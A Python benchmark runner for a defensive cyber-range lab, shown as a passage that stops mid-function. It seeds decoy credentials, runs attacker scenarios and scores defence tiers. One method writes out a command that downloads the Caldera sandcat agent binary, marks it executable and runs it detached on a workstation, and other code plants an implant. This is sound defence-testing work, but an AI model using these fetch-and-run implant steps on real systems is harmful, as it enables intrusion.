"""Bench runner: replay every scenario N times in the lab and score the doctrine.

    python -m bench run   --defense reference --reps 30 --label v0-reference
    python -m bench score results/v0-reference.json --baseline results/v0-none.json
    python -m bench compose

`run` writes results/<label>.json and reports/<label>.md.
`score` re-scores an existing results file (after recalibrating thresholds, say)
and exits with code 1 when a score drops below the baseline beyond tolerance:
a version is never shipped if one of its scores goes backwards.
`compose` regenerates lab/compose.yaml from the topology.
"""

import argparse
import contextlib
import datetime as dt
import json
import os
import random
import secrets
import statistics
import subprocess
import sys
import time
from pathlib import Path

import yaml

from bench import compose as compose_file
from bench import metrics
from bench.episode import build_episode
from bench.score import compare, refused, render_report, score

ROOT = Path(__file__).resolve().parent.parent
LAB = ROOT / "lab"
RUNTIME = LAB / "runtime"
REAL_LAB = LAB / "real"
REAL_RUNTIME = REAL_LAB / "runtime-real"
REAL_ATTACKER = REAL_LAB / "attacker"
DOCTRINE = ROOT / "doctrine" / "principes.yaml"
SCENARIOS = ROOT / "bench" / "scenarios.yaml"
REAL_SCENARIOS = ROOT / "bench" / "scenarios-real.yaml"
ENGINES = {"docker": ["docker", "compose"], "podman": ["podman", "compose"]}
# The pinned release-only Caldera adversary (ARM-8b, ADR-010); see lab/real/caldera.


def load_yaml(path):
    with open(path, encoding="utf-8") as fh:
        return yaml.safe_load(fh)


def env_file():
    """The settings file the lab runs with: .env when present, else .env.example."""
    local = ROOT / ".env"
    return local if local.exists() else ROOT / ".env.example"


def settings_environ():
    """The lab's settings file (``env_file``) as a mapping, overlaid by the real environment, for
    host-side commands that read settings the containers also read."""
    values = {}
    for line in env_file().read_text(encoding="utf-8").splitlines():
        line = line.strip()
        if line and not line.startswith("#") and "=" in line:
            key, _, value = line.partition("=")
            values[key.strip()] = value.strip()
    return {**values, **os.environ}


def wordlist(name, directory=None):
    directory = directory or (LAB / "attacker")
    lines = (directory / name).read_text(encoding="utf-8").splitlines()
    return [w.strip() for w in lines if w.strip() and not w.startswith("#")]


# A bait account a password-guesser is sure to try (it leads the common list) but
# that no employee ever uses, and a bait file that dangles a fake token.
BAIT_USER = "admin"
BAIT_FILE = "backup_credentials.txt"


def make_world(seed, wordlist_dir=None):
    """Secrets for one run. ws2 always has one weak account and the db token lying around.

    Every workstation also carries decoys: a bait account, a bait file and the
    fake token the file reveals. Legitimate users never touch any of them, so a
    contact is near-certain to be an intruder.

    `wordlist_dir` chooses which guessing lists the weak account is drawn from, so a
    run seeds a weak credential the matching terrain's attacker can actually find.
    """
    rng = random.Random(seed)

    def hexstr(n):
        return "".join(rng.choice("abcdef0123456789") for _ in range(n))

    def strong():
        return "".join(rng.choice("ABCDEFGHJKMNPQRSTUVWXYZ23456789") for _ in range(16))

    token = hexstr(24)
    decoy_token = hexstr(24)
    # The weak account is guessable but is never the bait name, so the two never clash.
    weak_user = rng.choice([u for u in wordlist("users.txt", wordlist_dir) if u != BAIT_USER])
    weak_password = rng.choice(wordlist("passwords.txt", wordlist_dir))
    decoys = {
        "decoy_users": [BAIT_USER],
        "decoy_files": {BAIT_FILE: f"db token: {decoy_token}"},
    }
    alice_password = strong()  # ws1 has no weak account, so this is only reachable if leaked
    return {
        "seed": seed,
        "hosts": {
            "ws1": {
                "users": {"alice": alice_password, "carol": strong()},
                "files": {"notes.txt": f"db token: {token}"},
                **decoys,
            },
            "ws2": {
                "users": {"dave": strong(), weak_user: weak_password},
                "files": {"notes.txt": f"db token: {token}"},
                **decoys,
            },
        },
        "db": {"token": token, "decoy_tokens": [decoy_token]},
        # What an attacker could buy or phish; only scenarios with `leak` receive it.
        # weak_account is guessable (ws2 has a weak password); strong_account is not —
        # ws1 carries only strong users, so guessing there fails and the adaptive adversary
        # must escalate to the leak (R3b, vision §3).
        "leaks": {
            "weak_account": {"host": "ws2", "user": weak_user, "password": weak_password},
            "strong_account": {"host": "ws1", "user": "alice", "password": alice_password},
        },
    }


def scenario_args(scenario, world):
    """Extra command-line options a scenario receives from the run's world."""
    leak = scenario.get("leak")
    if leak is None:
        return []
    creds = world["leaks"][leak]
    return ["--host", creds["host"], "--user", creds["user"], "--password", creds["password"]]


class Lab:
    def __init__(self, engine):
        self.base = [
            *ENGINES[engine],
            "--env-file",
            str(env_file()),
            "-f",
            str(compose_file.COMPOSE_FILE),
            "--profile",
            "defense",
        ]

    def _env(self):
        return {**os.environ, "LAB_UID": str(os.getuid()), "LAB_GID": str(os.getgid())}

    def __call__(self, *args, check=True, timeout=300):
        return subprocess.run(
            [*self.base, *args],
            cwd=LAB,
            env=self._env(),
            check=check,
            timeout=timeout,
            capture_output=True,
            text=True,
        )

    @contextlib.contextmanager
    def pipe(self, *args):
        """A long-lived exec with piped stdin/stdout, for the AI runner."""
        proc = subprocess.Popen(
            [*self.base, *args],
            cwd=LAB,
            env=self._env(),
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            text=True,
        )
        try:
            yield proc
        finally:
            if proc.stdin and not proc.stdin.closed:
                proc.stdin.close()
            try:
                proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                proc.kill()


def write_json(path, data):
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(data, indent=2), encoding="utf-8")
    os.replace(tmp, path)


def read_jsonl(directory):
    records = []
    for path in sorted(directory.glob("*.jsonl")):
        for line in path.read_text(encoding="utf-8").splitlines():
            try:
                records.append(json.loads(line))
            except ValueError:
                continue
    return sorted(records, key=lambda r: r.get("ts", 0))


def prepare_runtime():
    for sub in ("events", "world", "control", "groundtruth"):
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    write_json(RUNTIME / "control" / "isolated.json", {})
    write_json(RUNTIME / "world" / "world.json", {})


def reset_run(lab, seed, defense):
    if defense != "none":
        lab("stop", "-t", "1", "defender")
    for sub in ("events", "groundtruth"):
        # Empty the folders but keep them: they are bind-mounted into running containers,
        # and deleting the folder itself would leave the containers writing into a ghost.
        for path in (RUNTIME / sub).iterdir():
            path.unlink()
    world = make_world(seed)
    write_json(RUNTIME / "control" / "isolated.json", {})
    write_json(RUNTIME / "world" / "world.json", world)
    if defense != "none":
        lab("start", "defender")
    time.sleep(1.0)
    return world


def _drive_attacker(lab, scenario, seed, world, model):
    if scenario.get("driver") == "ai":
        from bench.ai import run_ai_episode

        run_ai_episode(lab, model, ai_limits())
    else:
        proc = lab(
            "exec", "-T", "attacker", "python", f"/attacker/{scenario['script']}",
            "--seed", str(seed), *scenario_args(scenario, world), check=False, timeout=180,
        )  # fmt: skip
        if proc.returncode != 0:
            raise RuntimeError(f"{scenario['id']} seed {seed} failed:\n{proc.stderr}")


def one_run(lab, scenario, seed, defense, settle_s, model=None):
    world = reset_run(lab, seed, defense)
    _drive_attacker(lab, scenario, seed, world, model)
    time.sleep(settle_s)
    return metrics.compute(read_jsonl(RUNTIME / "events"), read_jsonl(RUNTIME / "groundtruth"))


def one_episode(lab, scenario, seed, defense, settle_s, model=None):
    """Run a scenario once and capture it whole, for the console to replay (ARM-18)."""
    world = reset_run(lab, seed, defense)
    _drive_attacker(lab, scenario, seed, world, model)
    time.sleep(settle_s)
    events = read_jsonl(RUNTIME / "events")
    groundtruth = read_jsonl(RUNTIME / "groundtruth")
    measures = metrics.compute(events, groundtruth)
    return build_episode(
        scenario["id"], scenario["level"], defense, seed, events, groundtruth, measures
    )


def ai_limits():
    from lab.shared.settings import require

    return {
        "max_steps": require("AI_MAX_STEPS", int),
        "max_model_calls": require("AI_MAX_MODEL_CALLS", int),
        "timeout_s": require("AI_TIMEOUT_S", float),
    }


def build_model():
    """Build the LLM client from the environment. Fails fast if a setting is missing."""
    from bench import llm
    from lab.shared.settings import require

    return llm.make_model(llm.load_settings(require))


# --------------------------------------------------------------------------- #
# Real terrain (ARM-8, ADR-009): orchestrate real services instead of imitations.
#
# The flow mirrors the synthetic run, with two real differences: the services are
# force-recreated each run (so PostgreSQL re-reads the run's token and the sshd homes
# are clean), and a host-side telemetry reader (bench.realterrain) tails the real logs
# into runtime-real/events — the same events the synthetic services write themselves.
# Everything downstream (defender, metrics, score, doctrine) is unchanged.
# --------------------------------------------------------------------------- #


# The services whose real logs the reader turns into events, and the parser role each
# uses (bench.realterrain.PARSERS). Built from the topology so it follows the terrain.
# When `sense` is on (ARM-11, `--defense sentinel`), each workstation's patrol sidecar is
# tailed too: its line is parsed with the "patrol" role and names the host it watches.
def _real_log_hosts(sense=False, trap=False):
    from lab.shared import topology

    roles = {}
    for name, host in topology.HOSTS.items():
        role = host["role"]
        if role in ("workstation", "decoy", "treasure", "web"):
            roles[name] = role
    if sense:
        for host in topology.hosts_with_role("workstation"):
            roles[f"patrol-{host}"] = "patrol"
    # The tarpit (ARM-13, ADR-016) comes up with the defender, so it is tailed whenever a
    # defence is present (`trap`), not only under one tier. Its line names the client it held.
    if trap:
        roles["tarpit"] = "tarpit"
    return roles


class RealLab:
    """Drive lab/real/compose.yaml and the host-side telemetry reader."""

    def __init__(self, engine, caldera=False, enforce=False, sense=False, trap=False):
        self.engine = ENGINES[engine]
        self.reader = None
        # Release-only (ARM-8b, ADR-010): layer the pinned Caldera overlay and keep its
        # profile active on every compose call, so the adversary server comes up with the
        # terrain and stays addressable to `exec`.
        self.caldera = caldera
        # ARM-7/ARM-9, ADR-011/012: `--defense guard` and `--defense vanguard` add the
        # enforce profile (the guard sidecars) alongside the defender, so the defender's
        # order is actually carried out. Which guards start is chosen by _defense_services.
        self.enforce = enforce
        # ARM-11, ADR-014: `--defense sentinel` also adds the sense profile (the patrol
        # sidecars), so each watched host's call home is read and the foothold is named at
        # its first beacon, before it scans.
        self.sense = sense
        # ARM-13, ADR-016: whenever a defence is present (every tier but `none`), lay the
        # tarpit on the decoy host, so a scanner that walks into it loses its time (épuiser).
        self.trap = trap

    def _env(self):
        return {**os.environ, "LAB_UID": str(os.getuid()), "LAB_GID": str(os.getgid())}

    def _files(self):
        files = ["-f", str(compose_file.REAL_COMPOSE_FILE)]
        if self.caldera:
            files += ["-f", str(compose_file.REAL_CALDERA_FILE)]
        return files

    def compose(self, *args, profile=False, check=True, timeout=600):
        base = [*self.engine, "--env-file", str(env_file()), *self._files()]
        for name, active in (
            ("defense", profile),
            ("enforce", profile and self.enforce),
            ("sense", profile and self.sense),
            ("caldera", self.caldera),
        ):
            if active:
                base += ["--profile", name]
        return subprocess.run(
            [*base, *args], cwd=REAL_LAB, env=self._env(),
            check=check, timeout=timeout, capture_output=True, text=True,
        )  # fmt: skip

    def wait_db_ready(self, timeout_s=60.0):
        deadline = time.time() + timeout_s
        while time.time() < deadline:
            probe = self.compose("exec", "-T", "db", "pg_isready", "-U", "vault", check=False)
            if probe.returncode == 0:
                return
            time.sleep(1.0)
        raise RuntimeError("the real treasure (PostgreSQL) did not become ready in time")

    def wait_services_ready(self, timeout_s=90.0):
        """Wait until the treasure and every ssh host actually accept connections.

        The workstation entrypoint seeds the run's users *before* it starts sshd, so a
        host whose port answers has its accounts ready. Waiting here keeps a brute force
        from racing an unready sshd — a refused connection would burn a guess for nothing.
        """
        from lab.shared import topology

        self.wait_db_ready(timeout_s)
        port = topology.PORTS["auth"]
        # The decoy host is deliberately left out: nothing legitimate touches it, not even this
        # readiness probe, or that contact would itself trip the tripwire (ARM-12, ADR-015). It
        # is the same image as the workstations and comes up with them, so it is ready by the
        # time any scenario reaches it.
        ssh_hosts = [n for n, h in topology.HOSTS.items() if h["role"] == "workstation"]
        deadline = time.time() + timeout_s
        for host in ssh_hosts:
            probe_code = f"import socket; socket.create_connection(('{host}', {port}), 2).close()"
            while time.time() < deadline:
                probe = self.compose("exec", "-T", "attacker", "python3", "-c", probe_code,
                                     check=False)  # fmt: skip
                if probe.returncode == 0:
                    break
                time.sleep(1.0)
            else:
                raise RuntimeError(f"{host} sshd did not become ready in time")

    def wait_caldera_ready(self, timeout_s=180.0):
        """Wait until the Caldera REST API answers inside its own container.

        Caldera has no published port and no outbound access, so readiness is probed from
        inside with `exec` — the same channel the operation is driven through.
        """
        probe = "import urllib.request as u; u.urlopen('http://localhost:8888', timeout=2).read()"
        deadline = time.time() + timeout_s
        while time.time() < deadline:
            if self.compose("exec", "-T", "caldera", "python3", "-c", probe,
                            check=False).returncode == 0:  # fmt: skip
                return
            time.sleep(2.0)
        raise RuntimeError("the Caldera adversary server did not become ready in time")

    def isolated_hosts(self):
        """The hosts the published order currently names (read from /control)."""
        path = REAL_RUNTIME / "control" / "isolated.json"
        try:
            return set(json.loads(path.read_text(encoding="utf-8")).get("hosts", []))
        except (OSError, ValueError):
            return set()

    def containment_probes(self, foothold, targets, settle_s=1.5, wait_s=8.0):
        """Test, from the foothold, whether the army's eviction cut it off (ARM-9).

        Each probe is a plain TCP connect attempted from inside the foothold container, over
        the network — so an egress block refuses it — to a downstream target. The run first
        waits briefly for the order to name the foothold (the defender's decision) and for
        its guard to reconcile that order. Returns containment_probe events the metrics read:
        `reachable` false on a target means the firebreak held there.
        """
        deadline = time.time() + wait_s
        while foothold not in self.isolated_hosts() and time.time() < deadline:
            time.sleep(0.5)
        time.sleep(settle_s)  # let the foothold's guard reconcile the final order
        probe = (
            "import socket,sys\n"
            "try:\n"
            "    socket.create_connection((sys.argv[1], int(sys.argv[2])), 2).close()\n"
            "    sys.exit(0)\n"
            "except OSError:\n"
            "    sys.exit(1)\n"
        )
        records = []
        for host, port in targets:
            res = self.compose(
                "exec", "-T", foothold, "python3", "-c", probe, host, str(port), check=False
            )
            records.append(
                {
                    "ts": time.time(),
                    "host": "vanguard",
                    "type": "containment_probe",
                    "target": host,
                    "port": port,
                    "reachable": res.returncode == 0,
                }
            )
        return records

    def deploy_sandcat(self, target="ws2", group="red"):
        """Plant a Caldera sandcat agent on a workstation and let it beacon home.

        The workstation is the compromised foothold (Caldera's post-compromise model): it
        pulls the agent binary from the server over the internal office network — never the
        internet — and runs it detached so the operation's abilities execute there.

        Returns True if the agent registered, False if the army evicted the foothold before
        it could: under the sentinel defence a patrol catches the implant's very first call
        home, and the guard cuts it off during the pull or registration. That eviction is the
        defence winning, not a deployment failure, so the caller records the planting itself.
        """
        download = (
            "import urllib.request as u; "
            "r=u.Request('http://caldera:8888/file/download', method='POST', "
            "headers={'file':'sandcat.go','platform':'linux'}); "
            "open('/tmp/sc','wb').write(u.urlopen(r).read())"
        )
        run = (
            f'python3 -c "{download}" && chmod +x /tmp/sc && '
            f"/tmp/sc -server http://caldera:8888 -group {group} -v > /tmp/sc.log 2>&1"
        )
        self.compose("exec", "-d", "-T", target, "sh", "-c", run)
        # Give the agent time to register before an operation looks for it — unless the army
        # evicts the foothold at its first call home (sentinel), in which case it never will.
        deadline = time.time() + 60.0
        while time.time() < deadline:
            if target in self.isolated_hosts():
                return False
            probe = self.compose(
                "exec", "-T", "caldera", "python3", "/caldera-driver/driver.py", "--count",
                check=False,
            )  # fmt: skip
            if probe.returncode == 0 and probe.stdout.strip().isdigit() and int(probe.stdout) > 0:
                return True
            time.sleep(2.0)
        raise RuntimeError(f"the sandcat agent on {target} did not register with Caldera in time")

    def run_caldera_operation(self, adversary_id, group="red", timeout_s=180.0):
        """Run one pinned adversary operation and return its raw report.

        The driver script is mounted into the container and talks to the server on
        localhost; its stdout is the operation report, which `bench.caldera` reduces to
        ground truth.
        """
        proc = self.compose(
            "exec", "-T", "caldera", "python3", "/caldera-driver/driver.py",
            adversary_id, str(int(timeout_s)), group, timeout=timeout_s + 120,
        )  # fmt: skip
        return json.loads(proc.stdout)

    def start_reader(self):
        from bench import realterrain

        compose_cmd = [*self.engine, "--env-file", str(env_file()), *self._files()]  # fmt: skip
        self.reader = realterrain.LogReader(
            hosts=_real_log_hosts(sense=self.sense, trap=self.trap),
            log_stream=realterrain.compose_log_stream(compose_cmd, env=self._env()),
            events_dir=str(REAL_RUNTIME / "events"),
        ).start()

    def stop_reader(self):
        if self.reader is not None:
            self.reader.stop()
            self.reader = None

    def down(self):
        self.stop_reader()
        self.compose("down", "-t", "1", profile=True, check=False)


def real_prepare_runtime():
    for sub in ("events", "world", "control", "groundtruth"):
        (REAL_RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    write_json(REAL_RUNTIME / "control" / "isolated.json", {})
    write_json(REAL_RUNTIME / "world" / "world.json", {})
    (REAL_RUNTIME / "world" / "db_token").write_text("placeholder", encoding="utf-8")


def _defense_services(defense):
    # The defender decides (always, under any defence); the guards enforce and the patrols
    # sense. `guard` starts the treasure shield alone (ARM-7, ADR-011); `vanguard` starts a
    # guard on every machine, so a named foothold is evicted at its own interface (ARM-9,
    # ADR-012); `sentinel` adds a patrol on every workstation, so the foothold is named at
    # its first call home, before it scans (ARM-11, ADR-014). All are started after the
    # terrain is up and stopped before it is recreated, so each sidecar re-binds to a fresh
    # host each run.
    # The tarpit (ARM-13, ADR-016) is laid under every defence but `none`: it comes up with
    # the defender and holds a scanner that walks into it.
    if defense == "none":
        return []
    if defense == "reference":
        return ["defender", "tarpit"]
    from lab.shared import topology

    guards = [f"guard-{h}" for h in topology.hosts_with_role("treasure")]
    if defense in ("vanguard", "sentinel"):
        guards += [f"guard-{h}" for h in topology.hosts_with_role("workstation")]
    patrols = []
    if defense == "sentinel":
        patrols = [f"patrol-{h}" for h in topology.hosts_with_role("workstation")]
    return ["defender", "tarpit", *guards, *patrols]


def real_reset_run(lab, seed, defense):
    services = _defense_services(defense)
    if services:
        lab.compose("stop", "-t", "1", *services, profile=True, check=False)
    lab.stop_reader()
    for sub in ("events", "groundtruth"):
        for path in (REAL_RUNTIME / sub).iterdir():
            path.unlink()
    world = make_world(seed, REAL_ATTACKER)
    write_json(REAL_RUNTIME / "control" / "isolated.json", {})
    write_json(REAL_RUNTIME / "world" / "world.json", world)
    # PostgreSQL reads its password from this file on first init; a fresh container
    # each run means a fresh token takes effect (the image is never rebuilt for it).
    (REAL_RUNTIME / "world" / "db_token").write_text(world["db"]["token"], encoding="utf-8")
    # Force-recreate the services (defender is profiled out) so the token and the sshd
    # homes are rebuilt from this run's world. --renew-anon-volumes is essential: without
    # it compose keeps PostgreSQL's anonymous data volume across the recreate, so the
    # treasure would keep the first run's password and reject every later run's token.
    lab.compose("up", "-d", "--force-recreate", "--renew-anon-volumes", "--remove-orphans")
    lab.wait_services_ready()
    if lab.caldera:
        lab.wait_caldera_ready()
    # Start the defence (defender, guards, and — under sentinel — the patrol sidecars)
    # before the reader, so the reader can tail the patrols: a patrol is a profiled service,
    # and `compose logs -f patrol-<h>` finds nothing until the container exists. `logs -f`
    # replays each service's history before it follows, so the reader starting a moment
    # later still captures every line, and the attack has not begun yet.
    if services:
        lab.compose("up", "-d", *services, profile=True)
    lab.start_reader()
    time.sleep(1.5)
    return world


def real_caldera_run(lab, scenario, seed):
    """Drive one release-only Caldera operation and write its ground truth.

    The sandcat agent on a workstation runs the pinned adversary against the real
    treasure; the operation report is reduced to the same attack_step ground truth the
    hand-written attacker emits, so the defender, metrics and scoreboard are unchanged.
    """
    from bench import caldera as caldera_reduce

    adversary = scenario.get("adversary", caldera_reduce.CALDERA_ADVERSARY)
    foothold = scenario.get("foothold", "ws2")
    planted = time.time()
    registered = lab.deploy_sandcat(target=foothold)
    if not registered or foothold in lab.isolated_hosts():
        # The army caught the implant's call home and evicted the foothold before the
        # operation could run. The attacker still knows it planted the agent, so that
        # planting is the ground truth — an initial_access on the foothold at plant time,
        # exactly what `reduce_report` emits for a registered agent. No abilities ran.
        steps = [
            {
                "ts": planted,
                "type": "attack_step",
                "phase": "initial_access",
                "ok": True,
                "technique": caldera_reduce.FOOTHOLD_TECHNIQUE,
                "action": "agent_beacon",
                "target": foothold,
            }
        ]
    else:
        report = lab.run_caldera_operation(adversary, timeout_s=scenario.get("timeout_s", 180))
        steps = caldera_reduce.reduce_report(report)
        if not steps:
            raise RuntimeError(
                f"{scenario['id']} seed {seed}: the Caldera operation emitted no steps"
            )
    path = REAL_RUNTIME / "groundtruth" / "attacker.jsonl"
    with path.open("w", encoding="utf-8") as fh:
        for step in steps:
            fh.write(json.dumps(step, sort_keys=True) + "\n")


def real_autonomy_run(lab, scenario, seed, world):
    """Plant an on-host implant, have the général cut the foothold off and release it, then
    collect the implant's journal (ARM-91). The général's quarantine is the intermittent signal:
    the agent runs on the foothold through it, and bench/autonomy reads how much it kept working.

    The driver only plants and launches — the operator cannot reach a quarantined foothold — so
    the cut, the wait and the collection are driven here, as the command loop (ARM-87/88)."""
    from bench.general import CommandFile

    foothold = scenario.get("foothold", "ws2")
    cycles = scenario.get("cycles", 24)
    interval = scenario.get("interval", 1.0)
    warmup = scenario.get("warmup", 3)  # online cycles to see before cutting
    blackout = scenario.get("blackout", 4)  # offline cycles to see before releasing
    journal_remote = "/tmp/.implant.jsonl"
    stop_remote = "/tmp/.implant.stop"

    def journal():
        got = lab.compose("exec", "-T", foothold, "cat", journal_remote, check=False, timeout=30)
        lines = got.stdout.splitlines() if got.returncode == 0 else []
        return [json.loads(line) for line in lines if line.strip()]

    def wait_for(predicate, what, grace=60.0):
        """Poll the journal (reachable over docker exec even while the host is quarantined)
        until the agent's heartbeats satisfy `predicate`, or give up."""
        deadline = time.time() + cycles * interval + grace
        while time.time() < deadline:
            beats = [r for r in journal() if r.get("type") == "heartbeat"]
            if predicate(beats):
                return beats
            time.sleep(0.5)
        raise RuntimeError(f"{scenario['id']} seed {seed}: timed out waiting for {what}")

    command_path = REAL_RUNTIME / "control" / compose_file.COMMAND_FILE
    command_path.write_text("{}", encoding="utf-8")  # no stale order carries into this run
    tethered = "1" if scenario.get("tethered") else "0"
    proc = lab.compose(
        "exec", "-T", "attacker", "python3", f"/attacker/{scenario['script']}",
        "--seed", str(seed), "--cycles", str(cycles), "--interval", str(interval),
        "--tethered", tethered, *scenario_args(scenario, world), check=False, timeout=120,
    )  # fmt: skip
    if proc.returncode != 0 or "planted" not in proc.stdout:
        raise RuntimeError(
            f"{scenario['id']} seed {seed}: the implant did not plant:\n"
            f"{proc.stdout}\n{proc.stderr}"
        )
    general = CommandFile(command_path)
    isolation = {"sources": [], "hosts": [foothold]}
    # Drive the cut and release off the agent's own progress, not a stopwatch, so the capture
    # is deterministic however fast the guards start: cut once it is in contact, release once
    # the blackout has actually been felt.
    wait_for(lambda b: sum(not x["offline"] for x in b) >= warmup, "the implant to be in contact")
    general.add(isolation)  # the général cuts the foothold off from command
    wait_for(lambda b: sum(x["offline"] for x in b) >= blackout, "the blackout to be felt")
    general.remove(isolation)  # ...and releases it
    wait_for(
        lambda b: any(not x["offline"] for x in b if x["cycle"] > _last_offline(b)),
        "the link to return",
        grace=30.0,
    )
    lab.compose("exec", "-T", foothold, "touch", stop_remote, check=False, timeout=30)
    time.sleep(interval + 1.0)
    final = journal()
    if not final:
        raise RuntimeError(f"{scenario['id']} seed {seed}: the implant journal was empty")
    journal_dir = REAL_RUNTIME / "journal"
    journal_dir.mkdir(parents=True, exist_ok=True)
    (journal_dir / "implant.jsonl").write_text(
        "".join(json.dumps(r, sort_keys=True) + "\n" for r in final), encoding="utf-8"
    )


def _last_offline(beats):
    """The cycle of the last offline heartbeat seen so far, or 0 when none is."""
    offline = [b["cycle"] for b in beats if b["offline"]]
    return max(offline) if offline else 0


def real_one_run(lab, scenario, seed, defense, settle_s):
    world = real_reset_run(lab, seed, defense)
    if scenario.get("driver") == "caldera":
        real_caldera_run(lab, scenario, seed)
    elif scenario.get("driver") == "autonomy":
        real_autonomy_run(lab, scenario, seed, world)
    else:
        proc = lab.compose(
            "exec", "-T", "attacker", "python3", f"/attacker/{scenario['script']}",
            "--seed", str(seed), *scenario_args(scenario, world), check=False, timeout=300,
        )  # fmt: skip
        if proc.returncode != 0:
            raise RuntimeError(
                f"{scenario['id']} seed {seed} failed (rc={proc.returncode}):\n"
                f"{proc.stdout}\n{proc.stderr}"
            )
    time.sleep(settle_s)
    if "foothold_contained" in scenario.get("measures", []):
        _write_containment(lab, scenario)
    lab.stop_reader()
    return metrics.compute(
        read_jsonl(REAL_RUNTIME / "events"), read_jsonl(REAL_RUNTIME / "groundtruth")
    )


def real_one_episode(lab, scenario, seed, defense, settle_s):
    """Run one real-terrain scenario and capture it whole, for the console to replay (ARM-20).

    Mirrors real_one_run, but keeps the run's timeline — the real logs turned into events, the
    ground truth, and the defender's decisions — instead of only the scores. The episode is
    marked terrain="real" so the console never confuses a real attack with its synthetic rehearsal.
    """
    world = real_reset_run(lab, seed, defense)
    if scenario.get("driver") == "caldera":
        real_caldera_run(lab, scenario, seed)
    elif scenario.get("driver") == "autonomy":
        real_autonomy_run(lab, scenario, seed, world)
    else:
        proc = lab.compose(
            "exec", "-T", "attacker", "python3", f"/attacker/{scenario['script']}",
            "--seed", str(seed), *scenario_args(scenario, world), check=False, timeout=300,
        )  # fmt: skip
        if proc.returncode != 0:
            raise RuntimeError(
                f"{scenario['id']} seed {seed} failed (rc={proc.returncode}):\n"
                f"{proc.stdout}\n{proc.stderr}"
            )
    time.sleep(settle_s)
    if "foothold_contained" in scenario.get("measures", []):
        _write_containment(lab, scenario)
    lab.stop_reader()
    events = read_jsonl(REAL_RUNTIME / "events")
    groundtruth = read_jsonl(REAL_RUNTIME / "groundtruth")
    measures = metrics.compute(events, groundtruth)
    return build_episode(
        scenario["id"],
        scenario["level"],
        defense,
        seed,
        events,
        groundtruth,
        measures,
        terrain="real",
        intent=_caldera_intent(scenario),
    )


def _caldera_intent(scenario):
    """A Caldera scenario's planned phases (ARM-90), so its intruder is classed by its plan;
    None for our own attacker scripts, whose ground truth already records every step tried."""
    if scenario.get("driver") != "caldera":
        return None
    from bench.caldera import CALDERA_ADVERSARY, planned_phases

    return planned_phases(scenario.get("adversary", CALDERA_ADVERSARY))


def _write_containment(lab, scenario):
    """Probe, from the foothold, whether eviction cut it off, and record the result (ARM-9).

    The targets are two downstream hosts in the vault the foothold can reach before any
    enforcement — the treasure and the real web host. A treasure-side guard shields the
    treasure alone (so one target stays reachable); evicting the foothold at its own
    interface cuts both. Written as containment_probe events the metrics turn into
    `foothold_contained`; if the measure is not requested, no probe runs and it shows "—".
    """
    from lab.shared import topology

    foothold = scenario.get("foothold", "ws2")
    # The real web host is stock nginx on port 80 (the topology's 8080 is the synthetic web).
    targets = [("db", topology.PORTS["db"]), ("web", 80)]
    path = REAL_RUNTIME / "events" / "vanguard.jsonl"
    with path.open("w", encoding="utf-8") as fh:
        for rec in lab.containment_probes(foothold, targets):
            fh.write(json.dumps(rec, sort_keys=True) + "\n")


def cmd_run_real(args):
    doctrine = load_yaml(DOCTRINE)
    scenarios = load_yaml(REAL_SCENARIOS)["scenarios"]
    if args.scenario:
        scenarios = [s for s in scenarios if s["id"] in args.scenario]
    elif args.adversary == "caldera":
        # --adversary caldera asks for the release-only Caldera track specifically.
        scenarios = [s for s in scenarios if s.get("driver") == "caldera"]
    else:
        # The Caldera adversary is release-only (ADR-010): never part of a default run.
        scenarios = [s for s in scenarios if s.get("driver") != "caldera"]

    lab = RealLab(
        args.engine,
        caldera=any(s.get("driver") == "caldera" for s in scenarios),
        enforce=args.defense in ("guard", "vanguard", "sentinel"),
        sense=args.defense == "sentinel",
        trap=args.defense != "none",
    )
    real_prepare_runtime()
    print(f"Starting the REAL terrain ({args.engine}, {env_file().name})…", flush=True)
    compose_file.write_real()
    base_seed = args.seed if args.seed is not None else secrets.randbelow(10**6)
    results = {"scenarios": {}}
    context = {}
    try:
        for scenario in scenarios:
            runs = []
            for rep in range(args.reps):
                runs.append(real_one_run(lab, scenario, base_seed + rep, args.defense, args.settle))
                print(f"  {scenario['id']} run {rep + 1}/{args.reps}", flush=True)
            results["scenarios"][scenario["id"]] = {
                "level": scenario["level"],
                "measures": scenario["measures"],
                "runs": runs,
            }
            context[scenario["id"]] = summarise(runs)
    finally:
        if not args.keep_lab:
            lab.down()

    meta = {
        "label": args.label,
        "terrain": "real",
        "defense": args.defense,
        "doctrine_version": doctrine["version"],
        "reps": args.reps,
        "seed": base_seed,
        "date": dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds"),
        "context": context,
    }
    results["meta"] = meta
    results["board"] = score(doctrine, results)

    out = ROOT / "results" / f"{args.label}.json"
    out.parent.mkdir(exist_ok=True)
    out.write_text(json.dumps(results, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    return finish(doctrine, results, meta, args.baseline)


def summarise(runs):
    isolations = [r["isolation_time_s"] for r in runs if r["isolation_time_s"] is not None]
    return {
        "runs": len(runs),
        "attacks_succeeded": int(sum(r["attack_succeeded"] for r in runs)),
        "mean_detections": statistics.fmean(r["detections"] for r in runs),
        "median_isolation_s": round(statistics.median(isolations), 3) if isolations else None,
    }


def cmd_run(args):
    if args.terrain == "real":
        return cmd_run_real(args)
    if args.defense in ("guard", "vanguard"):
        # The synthetic services already honour an isolation order themselves; the guards
        # are the hand that enforces it on the real terrain (ADR-011, ADR-012).
        raise SystemExit(f"--defense {args.defense} is real-terrain only; add --terrain real")
    doctrine = load_yaml(DOCTRINE)
    scenarios = load_yaml(SCENARIOS)["scenarios"]
    if args.scenario:
        scenarios = [s for s in scenarios if s["id"] in args.scenario]
    elif not args.release:
        # Release-only scenarios (the AI adversary) stay out of the default and CI runs.
        scenarios = [s for s in scenarios if not s.get("release_only")]

    model = build_model() if any(s.get("driver") == "ai" for s in scenarios) else None
    lab = Lab(args.engine)
    prepare_runtime()
    print(f"Starting the lab ({args.engine}, settings from {env_file().name})…", flush=True)
    lab("up", "-d", "--remove-orphans")
    if args.defense == "none":
        lab("stop", "-t", "1", "defender")
    time.sleep(2.0)

    base_seed = args.seed if args.seed is not None else secrets.randbelow(10**6)
    results = {"scenarios": {}}
    context = {}
    try:
        for scenario in scenarios:
            runs = []
            for rep in range(args.reps):
                runs.append(
                    one_run(lab, scenario, base_seed + rep, args.defense, args.settle, model)
                )
